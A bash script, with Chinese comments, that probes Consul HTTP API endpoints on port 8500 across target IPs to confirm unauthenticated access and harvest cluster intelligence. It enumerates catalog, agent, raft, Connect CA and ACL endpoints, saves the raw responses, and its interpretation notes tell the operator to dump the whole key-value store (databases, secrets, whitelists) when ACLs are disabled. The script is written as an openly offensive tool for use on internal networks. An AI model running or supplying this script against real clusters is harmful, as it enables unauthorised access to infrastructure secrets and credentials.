#!/usr/bin/env bash
# Consul HTTP API (:8500) 未授权访问判定与情报收割
# 用法: bash consul_8500_unauth_read.sh <IP> [IP ...]
# 前置: 能路由到目标内网；本机有系统代理时必须 --noproxy '*'（否则非 HTTP 代理端口的探测会被吞掉）

set -u
IPS="${*:-198.18.6.248}"
OUT="./consul_out_$(date +%s)"
mkdir -p "$OUT"
CURL="curl -sS -m 8 --noproxy *"

probe() { # $1=ip $2=path  -> 打印 http_code + 前 400 字节
  local ip="$1" p="$2" f="$OUT/${ip//./_}_$(echo "$p" | tr '/' '_')"
  local code
  code=$(curl -sS -m 8 --noproxy '*' -o "$f" -w '%{http_code}' "http://$ip:8500$p" 2>/dev/null)
  printf '%-4s %-34s %s\n' "$code" "$p" "$(head -c 400 "$f" | tr -d '\n')"
}

for ip in $IPS; do
  echo "=================================================================="
  echo "## $ip : 8500"
  # --- 1) 身份确认 ---
  probe "$ip" /v1/status/leader
  probe "$ip" /v1/status/peers
  probe "$ip" /v1/agent/version
  # --- 2) 情报面（匿名常可读）---
  probe "$ip" /v1/catalog/datacenters
  probe "$ip" /v1/catalog/nodes
  probe "$ip" /v1/catalog/services
  probe "$ip" /v1/health/state/any
  probe "$ip" /v1/agent/checks
  probe "$ip" /v1/agent/members
  probe "$ip" /v1/operator/raft/configuration
  # --- 3) Connect / service mesh CA ---
  probe "$ip" /v1/connect/ca/roots
  probe "$ip" /v1/connect/ca/configuration
  # --- 4) ACL 边界（决定是情报面还是可直接拿凭据）---
  probe "$ip" /v1/kv/            # 200 + JSON 数组 => ACL 未启用，立刻全量 dump
  probe "$ip" /v1/kv/foo
  probe "$ip" /v1/agent/self
  probe "$ip" /v1/acl/token/self
  probe "$ip" /v1/acl/bootstrap
done

echo "=================================================================="
echo "原始响应已保存到: $OUT"
echo "判读:"
echo "  /v1/status/leader 200 且 body 形如 \"10.0.0.1:8300\"  => 确认 Consul"
echo "  /v1/kv/ 200 JSON 数组                                => ACL 未启用，dump 全部 KV（DB/密钥/白名单）"
echo "  /v1/kv/foo 403 key:read + /v1/agent/self 403         => default_policy=deny，仅情报面(info-leak)"
echo "  /v1/connect/ca/roots 200                             => 泄露 Connect CA 根证书 ID / TrustDomain"
